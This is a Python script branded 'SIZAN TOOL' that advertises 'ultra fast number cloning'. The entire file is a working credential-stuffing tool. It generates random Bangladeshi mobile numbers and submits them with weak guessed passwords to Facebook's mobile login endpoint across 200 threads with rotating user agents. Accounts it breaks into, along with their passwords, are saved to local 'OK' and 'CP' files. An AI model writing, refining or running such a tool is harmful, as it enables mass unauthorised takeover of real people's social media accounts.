#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# SIZAN TOOL - High Speed Number Cloning System
#-------------------------------------------------------------

import os
import sys
import time
import random
import re
import string
import threading
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
from bs4 import BeautifulSoup
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

#-------------------------------------------------------------
# COLOR DEFINITIONS
#-------------------------------------------------------------
RED = '\033[1;91m'
GREEN = '\033[1;92m'
YELLOW = '\033[1;93m'
BLUE = '\033[1;94m'
WHITE = '\033[1;97m'
RESET = '\033[0m'

#-------------------------------------------------------------
# SPEED OPTIMIZATION SETTINGS
#-------------------------------------------------------------
MAX_WORKERS = 200  # Maximum threads for maximum speed
BATCH_SIZE = 1000  # Process in batches
CONNECTION_POOL_SIZE = 100  # Connection pool size
TIMEOUT = 5  # Reduced timeout for speed
RETRIES = 1  # Minimal retries for speed

#-------------------------------------------------------------
# GLOBAL VARIABLES
#-------------------------------------------------------------
loop = 0
oks = []
cps = []
cp_cpx = []
ugen = []
user_list = []
results_lock = threading.Lock()
total_processed = 0
start_time = 0

# File paths
OK_FILE = os.path.join(os.getcwd(), "SIZAN-OK.txt")
CP_FILE = os.path.join(os.getcwd(), "SIZAN-CP.txt")

#-------------------------------------------------------------
# OPTIMIZED LOGO
#-------------------------------------------------------------
logo = f"""
{RED}    ███████╗██╗███████╗ █████╗ ███╗   ██╗{RESET}
{GREEN}    ██╔════╝██║╚══███╔╝██╔══██╗████╗  ██║{RESET}
{YELLOW}    ███████╗██║  ███╔╝ ███████║██╔██╗ ██║{RESET}
{BLUE}    ╚════██║██║ ███╔╝  ██╔══██║██║╚██╗██║{RESET}
{RED}    ███████║██║███████╗██║  ██║██║ ╚████║{RESET}
{GREEN}    ╚══════╝╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═══╝{RESET}
{WHITE} ┌─────────────────────────────────────────┐{RESET}
{WHITE} │ {GREEN}[✓] {WHITE}SPEED MODE : {GREEN}ULTRA FAST{RESET}              │
{WHITE} │ {GREEN}[✓] {WHITE}THREADS   : {GREEN}{MAX_WORKERS}{RESET}                     │
{WHITE} │ {GREEN}[✓] {WHITE}STATUS    : {GREEN}OPTIMIZED{RESET}                   │
{WHITE} └─────────────────────────────────────────┘{RESET}"""

#-------------------------------------------------------------
# OPTIMIZED SESSION CREATION
#-------------------------------------------------------------
def create_optimized_session():
    """Create optimized session for maximum speed"""
    session = requests.Session()
    
    # Configure connection pooling
    adapter = HTTPAdapter(
        pool_connections=CONNECTION_POOL_SIZE,
        pool_maxsize=CONNECTION_POOL_SIZE,
        max_retries=Retry(total=RETRIES, backoff_factor=0.1),
        pool_block=False
    )
    
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    
    # Disable unnecessary features for speed
    session.keep_alive = False
    session.stream = False
    
    # Set headers for speed
    session.headers.update({
        'Connection': 'close',
        'Accept-Encoding': 'gzip, deflate',
        'Cache-Control': 'no-cache',
        'Pragma': 'no-cache'
    })
    
    return session

#-------------------------------------------------------------
# FAST USER AGENT GENERATOR
#-------------------------------------------------------------
def generate_fast_user_agents():
    """Generate minimal user agents for speed"""
    global ugen
    ugen = []
    
    # Predefined fast user agents (no generation delay)
    fast_agents = [
        'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.131 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/93.0.4577.62 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.71 Mobile Safari/537.36',
        'Mozilla/5.0 (Linux; Android 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36'
    ]
    
    ugen = fast_agents * 20  # Duplicate for variety
    print(f'{GREEN}[✓] Fast user agents loaded: {len(ugen)}{RESET}')

#-------------------------------------------------------------
# OPTIMIZED APP CHECKER (Lightweight)
#-------------------------------------------------------------
def cek_apk_fast(session, coki):
    """Lightweight app checker for speed"""
    try:
        # Single request for both checks
        response = session.get(
            "https://mbasic.facebook.com/settings/apps/tabbed/?tab=active",
            cookies={"cookie": coki},
            timeout=TIMEOUT
        )
        if 'form' in response.text:
            return True
    except:
        pass
    return False

#-------------------------------------------------------------
# FAST CRACKING FUNCTION
#-------------------------------------------------------------
def fast_crack(uid, pwx):
    """Ultra-fast cracking function"""
    global oks, cps, total_processed, loop
    
    try:
        ps = pwx[0]
        pro = random.choice(ugen) if ugen else 'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36'
        
        # Create fast session
        session = create_optimized_session()
        
        try:
            # Fast login request
            free_fb = session.get('https://mbasic.facebook.com', timeout=TIMEOUT).text
            
            # Fast regex extraction
            lsd = re.search('name="lsd" value="([^"]+)"', free_fb)
            if not lsd:
                return
            
            log_data = {
                "lsd": lsd.group(1),
                "email": uid,
                "pass": ps,
                "login": "Log In"
            }
            
            headers = {
                'user-agent': pro,
                'content-type': 'application/x-www-form-urlencoded'
            }
            
            # Fast login post
            response = session.post(
                'https://mbasic.facebook.com/login/device-based/login/async/',
                data=log_data,
                headers=headers,
                timeout=TIMEOUT,
                allow_redirects=False
            )
            
            log_cookies = session.cookies.get_dict()
            
            # Fast check
            if 'c_user' in log_cookies:
                coki = ";".join([f"{k}={v}" for k, v in log_cookies.items()])
                cid = log_cookies.get('c_user', 'unknown')
                
                with results_lock:
                    print(f'\r{GREEN}[OK] {uid} | {ps}{RESET}')
                    
                    # Fast file write
                    with open(OK_FILE, 'a') as f:
                        f.write(f'{cid} | {ps}\n')
                    oks.append(cid)
                    total_processed += 1
                    
            elif 'checkpoint' in response.text.lower():
                if cp_cpx and 'y' in cp_cpx:
                    with results_lock:
                        print(f'\r{YELLOW}[CP] {uid} | {ps}{RESET}')
                        with open(CP_FILE, 'a') as f:
                            f.write(f'{uid} | {ps}\n')
                        cps.append(uid)
                        total_processed += 1
                        
        except:
            pass
            
    except:
        pass
    
    # Update progress
    with results_lock:
        loop += 1

#-------------------------------------------------------------
# BATCH PROCESSING FUNCTION
#-------------------------------------------------------------
def process_batch(batch_data, code):
    """Process a batch of numbers in parallel"""
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        futures = []
        for number in batch_data:
            uid = code + number
            pwx = [number, 'bangladesh']
            futures.append(executor.submit(fast_crack, uid, pwx))
        
        # Wait for all futures to complete
        for future in as_completed(futures):
            try:
                future.result()
            except:
                pass

#-------------------------------------------------------------
# MAIN CLONING FUNCTION (SPEED OPTIMIZED)
#-------------------------------------------------------------
def fast_bd_cloning():
    """Ultra-fast Bangladesh number cloning"""
    global oks, cps, user_list, total_processed, loop, start_time
    
    clear()
    user_list = []
    oks = []
    cps = []
    total_processed = 0
    loop = 0
    
    print(f'\n{GREEN}[⚡] ULTRA FAST MODE ENABLED{RESET}')
    print(f'{GREEN}[⚡] MAX THREADS: {MAX_WORKERS}{RESET}')
    print(f'{GREEN}[⚡] BATCH SIZE: {BATCH_SIZE}{RESET}')
    linex()
    
    print(f'\n{GREEN}[√] BD CODE : 017/019/016/018/013/014/015{RESET}')
    linex()
    code = input(f'{GREEN}[?] CHOOSE : {RESET}')
    
    clear()
    print(logo)
    print(f'\n{GREEN}[√] EXAMPLE : 1000/5000/10000/50000/100000{RESET}')
    linex()
    
    try:
        limit = int(input(f'{GREEN}[?] CHOOSE : {RESET}'))
    except ValueError:
        limit = 10000
        print(f'{YELLOW}[!] Using default limit: 10000{RESET}')
    
    linex()
    xd_cp = input(f'{GREEN}[?] Save CP Accounts? [{GREEN}Y{RESET}/{RED}N{RESET}]: {RESET}')
    
    cp_cpx.clear()
    if xd_cp in ['y', 'Y', 'yes', 'Yes', '1']:
        cp_cpx.append('y')
    else:
        cp_cpx.append('n')
    
    # Fast number generation
    print(f'\n{GREEN}[+] Generating {limit} numbers...{RESET}')
    start_gen = time.time()
    
    # Batch generation for speed
    for _ in range(limit):
        nmp = ''.join(random.choices(string.digits, k=8))
        user_list.append(nmp)
    
    gen_time = time.time() - start_gen
    print(f'{GREEN}[+] Generated in {gen_time:.2f} seconds{RESET}')
    
    # Start cracking
    clear()
    print(logo)
    print(f'\n{GREEN}[+] Choice Code: {code}{RESET}')
    print(f'{GREEN}[+] Total Numbers: {limit}{RESET}')
    print(f'{GREEN}[+] Threads: {MAX_WORKERS}{RESET}')
    print(f'{YELLOW}[!] Ultra Fast Mode Active{RESET}')
    linex()
    
    start_time = time.time()
    
    # Process in batches for memory efficiency
    for i in range(0, len(user_list), BATCH_SIZE):
        batch = user_list[i:i + BATCH_SIZE]
        process_batch(batch, code)
        
        # Show speed stats
        elapsed = time.time() - start_time
        speed = total_processed / elapsed if elapsed > 0 else 0
        eta = (limit - total_processed) / speed if speed > 0 else 0
        
        sys.stdout.write(f'\r{GREEN}[Speed: {speed:.0f}/s] [ETA: {eta:.0f}s] [Total: {total_processed}/{limit}]{RESET}')
        sys.stdout.flush()
    
    # Final statistics
    elapsed_total = time.time() - start_time
    avg_speed = total_processed / elapsed_total if elapsed_total > 0 else 0
    
    print(f'\n\n{GREEN}╔════════════════════════════════════════╗{RESET}')
    print(f'{GREEN}║         CLONING COMPLETED!            ║{RESET}')
    print(f'{GREEN}╠════════════════════════════════════════╣{RESET}')
    print(f'{GREEN}║ Total Numbers : {WHITE}{limit}{RESET}')
    print(f'{GREEN}║ OK Accounts   : {WHITE}{len(oks)}{RESET}')
    print(f'{GREEN}║ CP Accounts   : {WHITE}{len(cps)}{RESET}')
    print(f'{GREEN}║ Time Elapsed  : {WHITE}{elapsed_total:.2f}s{RESET}')
    print(f'{GREEN}║ Avg Speed     : {WHITE}{avg_speed:.0f}/s{RESET}')
    print(f'{GREEN}╚════════════════════════════════════════╝{RESET}')
    
    print(f'\n{GREEN}OK File: {OK_FILE}{RESET}')
    if cp_cpx and 'y' in cp_cpx:
        print(f'{YELLOW}CP File: {CP_FILE}{RESET}')
    
    linex()
    input(f'\n{GREEN}Press Enter to continue...{RESET}')

#-------------------------------------------------------------
# UTILITY FUNCTIONS
#-------------------------------------------------------------
def linex():
    print(f'{WHITE} ──────────────────────────────────────────{RESET}')

def clear():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(logo)

def loading_fast():
    """Fast loading animation"""
    print(f'{GREEN}Initializing Ultra Fast Mode...{RESET}')
    time.sleep(0.5)

#-------------------------------------------------------------
# MAIN MENU
#-------------------------------------------------------------
def main_menu():
    """Main menu function"""
    while True:
        clear()
        print(f'\n{GREEN} [1] ULTRA FAST CLONING (MAX SPEED){RESET}')
        print(f'{GREEN} [0] EXIT{RESET}')
        linex()
        
        try:
            option = input(f' {GREEN}[?] SELECT: {RESET}')
            
            if option in ['1', '01']:
                fast_bd_cloning()
            elif option in ['0', '00']:
                clear()
                print(f'\n{GREEN}Thanks for using SIZAN Ultra Fast Tool!{RESET}')
                print(f'{GREEN}Goodbye! 👋{RESET}')
                sys.exit(0)
            else:
                print(f'\n{RED}[!] Invalid Option!{RESET}')
                time.sleep(1)
        except KeyboardInterrupt:
            clear()
            sys.exit(0)

#-------------------------------------------------------------
# INITIALIZATION
#-------------------------------------------------------------
def initialize():
    """Fast initialization"""
    clear()
    print(f'{GREEN}[⚡] Loading Ultra Fast Mode...{RESET}')
    generate_fast_user_agents()
    loading_fast()
    print(f'{GREEN}[✓] Ready!{RESET}')
    time.sleep(0.5)

#-------------------------------------------------------------
# RUN MAIN
#-------------------------------------------------------------
if __name__ == "__main__":
    try:
        initialize()
        main_menu()
    except KeyboardInterrupt:
        clear()
        sys.exit(0)